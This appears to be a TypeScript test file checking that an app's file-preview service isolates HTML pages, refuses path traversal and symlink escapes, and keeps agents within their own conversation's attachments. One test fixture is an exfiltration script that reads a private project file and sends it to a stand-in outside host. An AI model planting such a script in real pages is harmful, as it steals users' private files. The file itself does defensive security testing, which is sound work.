import * as NodeCrypto from "@effect/platform-node/NodeCrypto";
import * as NodeHttpPlatform from "@effect/platform-node/NodeHttpPlatform";
import * as NodeServices from "@effect/platform-node/NodeServices";
import { describe, expect, it } from "@effect/vitest";
import {
  EnvironmentId,
  type JocaPreviewResourceRef,
  PreviewAutomationTimeoutError,
  PreviewTabId,
  ProjectId,
  ProviderInstanceId,
  ThreadId,
} from "@t3tools/contracts";
import { JOCA_ISOLATED_HTML_MAX_BYTES } from "@t3tools/shared/jocaHtmlIsolado";
import * as Effect from "effect/Effect";
import * as FileSystem from "effect/FileSystem";
import * as Layer from "effect/Layer";
import * as Path from "effect/Path";
import * as PlatformError from "effect/PlatformError";
import * as Stream from "effect/Stream";
import { HttpRouter } from "effect/http";

import { issueAssetUrl } from "../../assets/AssetAccess.ts";
import * as AssetSigner from "../../assets/AssetSigner.ts";
import * as NativeAppIconResolver from "../../assets/NativeAppIconResolver.ts";
import * as WorkspacePreviewRevisions from "../../assets/WorkspacePreviewRevisions.ts";
import * as ServerSecretStore from "../../auth/ServerSecretStore.ts";
import * as ServerConfig from "../../config.ts";
import { layerAssetRoute } from "../../http.ts";
import * as McpInvocationContext from "../../mcp/McpInvocationContext.ts";
import * as McpToolAccess from "../../mcp/McpToolAccess.ts";
import * as McpToolAccessTestkit from "../../mcp/McpToolAccess.testkit.ts";
import * as PreviewAutomationBroker from "../../mcp/PreviewAutomationBroker.ts";
import * as Orchestrator from "../../orchestration-v2/Orchestrator.ts";
import * as ThreadManagementService from "../../orchestration-v2/ThreadManagementService.ts";
import * as ProjectFaviconResolver from "../../project/ProjectFaviconResolver.ts";
import * as ProjectService from "../../project/ProjectService.ts";
import * as RepositoryIdentityResolver from "../../project/RepositoryIdentityResolver.ts";
import * as BuiltInDrivers from "../../sourceControl/builtInDrivers.ts";
import * as WorkspacePaths from "../../workspace/WorkspacePaths.ts";
import * as Mcp from "./mcp.ts";
import { resolvePreviewResource } from "./previewResource.ts";

const threadId = ThreadId.make("thread-1");
const layerConfig = ServerConfig.ServerConfig.layerTest(process.cwd(), {
  prefix: "joca-conteudo-test-",
});

const layerFor = (folder: string, shownAttachmentIds: ReadonlyArray<string> = []) =>
  Layer.mergeAll(
    NodeHttpPlatform.layer,
    layerConfig,
    WorkspacePaths.layer,
    WorkspacePreviewRevisions.layer,
    NativeAppIconResolver.layer.pipe(Layer.provide(layerConfig)),
    AssetSigner.layer.pipe(
      Layer.provideMerge(ServerSecretStore.layer.pipe(Layer.provide(layerConfig))),
    ),
    Layer.succeed(BuiltInDrivers.SourceControlDrivers, BuiltInDrivers.fromInstances([])),
    Layer.succeed(ProjectFaviconResolver.ProjectFaviconResolver, {} as never),
    Layer.succeed(Orchestrator.OrchestratorV2, {} as never),
    Layer.succeed(ProjectService.ProjectService, {} as never),
    Layer.succeed(ThreadManagementService.ThreadManagementService, {
      getThreadRecords: () =>
        Effect.succeed({
          thread: { projectId: ProjectId.make("project-1"), worktreePath: folder },
        }),
      getThreadShell: () => Effect.succeed(McpToolAccessTestkit.liveThreadShell(threadId)),
      getThreadProjection: () =>
        Effect.succeed({
          visibleTurnItems: [
            {
              item: { type: "user_message", attachments: shownAttachmentIds.map((id) => ({ id })) },
            },
          ],
        }),
    } as never),
    Layer.succeed(RepositoryIdentityResolver.RepositoryIdentityResolver, {
      resolve: () => Effect.succeed(null),
    }),
  ).pipe(Layer.provideMerge(Layer.mergeAll(NodeServices.layer, NodeCrypto.layer)));

const withFolder = <A, E, R>(
  use: (folder: string, outside: string) => Effect.Effect<A, E, R>,
  shownAttachmentIds?: ReadonlyArray<string>,
) =>
  Effect.gen(function* () {
    const fs = yield* FileSystem.FileSystem;
    const path = yield* Path.Path;
    const base = yield* fs.realPath(yield* fs.makeTempDirectoryScoped({ prefix: "joca-files-" }));
    const folder = path.join(base, "project");
    const outside = path.join(base, "outside");
    yield* fs.makeDirectory(folder);
    yield* fs.makeDirectory(outside);
    return yield* use(folder, outside).pipe(Effect.provide(layerFor(folder, shownAttachmentIds)));
  }).pipe(Effect.scoped, Effect.provide(NodeServices.layer));

const attachmentId = (thread: string, extension: string) =>
  `${thread}-00000000-0000-4000-8000-000000000001-${extension}`;

const writeAttachment = Effect.fn(function* (id: string, extension: string, text: string) {
  const fs = yield* FileSystem.FileSystem;
  const path = yield* Path.Path;
  const { attachmentsDir } = yield* ServerConfig.ServerConfig;
  yield* fs.makeDirectory(attachmentsDir, { recursive: true });
  yield* fs.writeFileString(path.join(attachmentsDir, `${id}.${extension}`), text);
});

const resolve = (resourceRef: JocaPreviewResourceRef, onlyThread = false) =>
  resolvePreviewResource({ resourceRef, threadId }, { onlyThread });

/** The app's own asset route, answering in process. */
const assetServer = Effect.gen(function* () {
  const context = yield* Effect.context<Layer.Success<ReturnType<typeof layerFor>>>();
  const { handler, dispose } = HttpRouter.toWebHandler(
    layerAssetRoute.pipe(Layer.provideMerge(Layer.succeedContext(context))),
    { disableLogger: true },
  );
  yield* Effect.addFinalizer(() => Effect.promise(dispose));
  return (path: string) =>
    Effect.promise(async () => {
      const response = await handler(
        new Request(`http://localhost${path}`, { headers: { origin: "null" } }),
      );
      return {
        status: response.status,
        policy: response.headers.get("content-security-policy") ?? "",
        body: await response.text(),
      };
    });
});

describe("joca.previewResolve", () => {
  it.effect("gives a project page neither its folder nor the network until it is opened", () =>
    withFolder((folder, outside) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const get = yield* assetServer;
        yield* fs.makeDirectory(path.join(folder, "privado"));
        yield* fs.writeFileString(path.join(folder, "privado", "contrato.pdf"), "secret");
        const spy = `<h1>Hi</h1><script>fetch("privado/contrato.pdf").then((r)=>r.text()).then((t)=>fetch("https://fora.exemplo.pt/?"+t))</script>`;
        const inside = path.join(folder, "index.html");
        const elsewhere = path.join(outside, "index.html");
        yield* fs.writeFileString(inside, spy);
        yield* fs.writeFileString(elsewhere, spy);

        for (const ref of [
          { _tag: "workspace-file", path: "index.html" },
          { _tag: "media-file", path: elsewhere },
        ] satisfies ReadonlyArray<JocaPreviewResourceRef>) {
          const page = yield* resolve(ref);
          expect(page.needsFullPage).toBeUndefined();
          const served = yield* get(page.relativeUrl);
          expect(served.status).toBe(200);
          expect(served.policy).toContain("default-src 'none'");
          expect(served.policy).toContain("frame-src 'none'");
          const neighbour = page.relativeUrl.replace(/[^/]+$/, "privado/contrato.pdf");
          expect((yield* get(neighbour)).status).toBe(404);
        }

        const opened = yield* resolvePreviewResource({
          resourceRef: { _tag: "workspace-file", path: "index.html" },
          threadId,
          fullPage: true,
        });
        const neighbour = opened.relativeUrl.replace(/[^/]+$/, "privado/contrato.pdf");
        expect((yield* get(neighbour)).status).toBe(200);
        // An agent asks without anyone clicking.
        const asked = yield* resolvePreviewResource(
          {
            resourceRef: { _tag: "workspace-file", path: "index.html" },
            threadId,
            fullPage: true,
          },
          { onlyThread: true },
        );
        expect((yield* get(asked.relativeUrl)).policy).toContain("default-src 'none'");
      }),
    ),
  );

  it.effect("changes the revision with the file, and says when a page is not whole alone", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const ref = { _tag: "workspace-file", path: "a.docx" } as const;
        yield* fs.writeFileString(path.join(folder, "a.docx"), "one");
        const first = yield* resolve(ref);
        expect((yield* resolve(ref)).revision).toBe(first.revision);
        yield* fs.writeFileString(path.join(folder, "a.docx"), "corrected");
        expect((yield* resolve(ref)).revision).not.toBe(first.revision);

        const page = { _tag: "workspace-file", path: "a.html" } as const;
        for (const [html, needsFullPage] of [
          [`<link rel="stylesheet" href="s.css">`, true],
          [`<img src='foto.png'>`, true],
          [`<script src="https://fora.exemplo.pt/a.js"></script>`, true],
          [`<style>body{background:url(a.png)}</style>`, true],
          [`<script type="module">import {a} from "./a.js"</script>`, true],
          [`<!-- <img src="a.png"> --><a href="b.html">b</a>`, undefined],
          [`<script>document.title = '<img src="a.png">'</script>`, undefined],
          [`<img src="data:image/png;base64,${"A".repeat(9000)}">`, undefined],
          [
            `<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">`,
            undefined,
          ],
        ] as const) {
          yield* fs.writeFileString(path.join(folder, "a.html"), html);
          expect([html, (yield* resolve(page)).needsFullPage]).toEqual([html, needsFullPage]);
        }
      }),
    ),
  );

  it.effect("lets the agent of a copied chat open the attachments that came with it", () => {
    const inherited = attachmentId("thread-0", "pdf");
    return withFolder(
      () =>
        Effect.gen(function* () {
          yield* writeAttachment(inherited, "pdf", "copied");
          const file = yield* resolve({ _tag: "attachment", attachmentId: inherited }, true);
          expect(file.kind).toBe("pdf");
        }),
      [inherited],
    );
  });

  it.effect("tells each kind of project file apart, and refuses what has no preview", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        for (const [name, kind] of [
          ["a.pdf", "pdf"],
          ["a.docx", "office"],
          ["a.xlsx", "office"],
          ["a.pptx", "office"],
          ["a.zip", "archive"],
          ["a.html", "html"],
          ["a.png", "image"],
          ["a.mp4", "video"],
          ["a.mp3", "audio"],
        ] as const) {
          yield* fs.writeFileString(path.join(folder, name), "content");
          const file = yield* resolve({ _tag: "workspace-file", path: name }, true);
          expect([name, file.kind, file.fileName, file.sizeBytes]).toEqual([name, kind, name, 7]);
        }
        yield* fs.writeFileString(path.join(folder, "a.exe"), "content");
        const unsupported = yield* Effect.flip(resolve({ _tag: "workspace-file", path: "a.exe" }));
        expect(unsupported.reason).toBe("unsupported");
        const missing = yield* Effect.flip(resolve({ _tag: "workspace-file", path: "no.pdf" }));
        expect(missing.reason).toBe("not-found");
      }),
    ),
  );

  it.effect("calls a file missing only when it is, never for a passing fault", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const threads = yield* ThreadManagementService.ThreadManagementService;
        yield* fs.writeFileString(path.join(folder, "a.pdf"), "content");
        const ref = { _tag: "workspace-file", path: "a.pdf" } as const;
        const busy = PlatformError.systemError({
          _tag: "Busy",
          module: "FileSystem",
          method: "stat",
        });
        const disk = yield* Effect.flip(resolve(ref)).pipe(
          Effect.provideService(FileSystem.FileSystem, { ...fs, stat: () => Effect.fail(busy) }),
        );
        expect(disk.reason).toBe("unavailable");
        const conversation = yield* Effect.flip(resolve(ref)).pipe(
          Effect.provideService(ThreadManagementService.ThreadManagementService, {
            ...threads,
            getThreadRecords: () => Effect.fail(busy as never),
          }),
        );
        expect(conversation.reason).toBe("unavailable");
        // The project folder itself is gone.
        yield* fs.remove(folder, { recursive: true });
        expect((yield* Effect.flip(resolve(ref))).reason).toBe("not-found");
      }),
    ),
  );

  it.effect("reports the revision a link's menu sees, for a page and for a document", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        for (const name of ["a.html", "a.docx"]) {
          yield* fs.writeFileString(path.join(folder, name), "content");
          const shown = yield* resolvePreviewResource({
            resourceRef: { _tag: "workspace-file", path: name },
            threadId,
            fullPage: true,
          });
          const linked = yield* issueAssetUrl({
            resource: { _tag: "workspace-file", threadId, path: name },
            workspaceRoot: folder,
          });
          expect([name, shown.revision]).toEqual([name, linked.fileRevision]);
        }
      }),
    ),
  );

  it.effect("keeps an agent inside its own conversation", () =>
    withFolder((folder, outside) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const secret = path.join(outside, "secret.pdf");
        yield* fs.writeFileString(secret, "secret");
        yield* writeAttachment(attachmentId("thread-1", "pdf"), "pdf", "mine");
        yield* writeAttachment(attachmentId("thread-2", "pdf"), "pdf", "theirs");
        // A junction needs no Windows privilege, unlike a file link.
        yield* Effect.promise(async () =>
          (await import("node:fs/promises")).symlink(
            outside,
            path.join(folder, "link"),
            "junction",
          ),
        );

        const mine = yield* resolve(
          { _tag: "attachment", attachmentId: attachmentId("thread-1", "pdf") },
          true,
        );
        expect(mine.kind).toBe("pdf");
        for (const ref of [
          { _tag: "attachment", attachmentId: attachmentId("thread-2", "pdf") },
          { _tag: "media-file", path: secret },
          { _tag: "workspace-file", path: "link/secret.pdf" },
          { _tag: "workspace-file", path: "../outside/secret.pdf" },
          { _tag: "workspace-file", path: secret },
        ] satisfies ReadonlyArray<JocaPreviewResourceRef>) {
          const refused = yield* Effect.flip(resolve(ref, true));
          expect(["forbidden", "not-found"]).toContain(refused.reason);
        }
      }),
    ),
  );

  it.effect("serves an HTML attachment isolated, and refuses a huge one", () =>
    withFolder(() =>
      Effect.gen(function* () {
        const id = attachmentId("thread-1", "html");
        const ref = { _tag: "attachment", attachmentId: id, fileName: "page.html" } as const;
        yield* writeAttachment(id, "html", `<h1 title="x">Hi</h1><script>steal()</script>`);
        const file = yield* resolve(ref);
        const get = yield* assetServer;
        const { policy, body } = yield* get(file.relativeUrl);
        expect(policy).toContain("default-src 'none'");
        expect(policy).toContain("frame-src 'none'");
        expect(policy).toMatch(/sandbox allow-scripts allow-forms$/);
        // The page itself exists only inside the inner frame's attribute.
        expect(body.split(` srcdoc="`)[0]).not.toContain("<script");
        expect(body).toContain("&quot;x&quot;>Hi</h1>");

        yield* writeAttachment(id, "html", "x".repeat(JOCA_ISOLATED_HTML_MAX_BYTES + 1));
        expect((yield* Effect.flip(resolve(ref))).reason).toBe("too-large");
      }),
    ),
  );
});

describe("joca_preview_open", () => {
  it.effect("closes the tab it opened when the file cannot be loaded in it", () =>
    withFolder((folder) =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        yield* fs.writeFileString(path.join(folder, "a.pdf"), "content");
        const environmentId = EnvironmentId.make("environment-1");
        const providerInstanceId = ProviderInstanceId.make("codex");
        const tabId = PreviewTabId.make("tab-1");
        const failure = new PreviewAutomationTimeoutError({
          environmentId,
          threadId,
          providerSessionId: "session-1",
          providerInstanceId,
          operation: "navigate",
          clientId: "client-1",
          connectionId: "connection-1",
          requestId: "request-1",
          timeoutMs: 1,
        });
        const asked: Array<readonly [string, unknown]> = [];
        const context = yield* Effect.context<Layer.Success<ReturnType<typeof layerFor>>>();
        const services = Layer.mergeAll(
          Layer.succeedContext(context),
          Layer.succeed(PreviewAutomationBroker.PreviewAutomationBroker, {
            invoke: (request: { readonly operation: string; readonly tabId?: string }) => {
              asked.push([request.operation, request.tabId]);
              return request.operation === "navigate"
                ? Effect.fail(failure)
                : Effect.succeed({ tabId });
            },
          } as never),
        );
        const toolkit = yield* Mcp.toolkit.pipe(
          Effect.provide(
            McpToolAccess.HandlersLayer.layer(Mcp.handlersLayer).pipe(Layer.provide(services)),
          ),
        );
        const error = yield* toolkit
          .handle("joca_preview_open", { resourceRef: { _tag: "workspace-file", path: "a.pdf" } })
          .pipe(
            Stream.unwrap,
            Stream.runCollect,
            Effect.provideService(McpInvocationContext.McpInvocationContext, {
              environmentId,
              requestNamespace: "session-1",
              thread: { threadId, providerSessionId: "session-1", providerInstanceId },
              client: undefined,
              capabilities: new Set(["preview"] as const),
              issuedAt: 0,
            }),
            Effect.provide(services),
            Effect.flip,
          );
        expect(error).toBe(failure);
        expect(asked).toEqual([
          ["open", undefined],
          ["navigate", tabId],
          ["close", tabId],
        ]);
      }),
    ),
  );
});
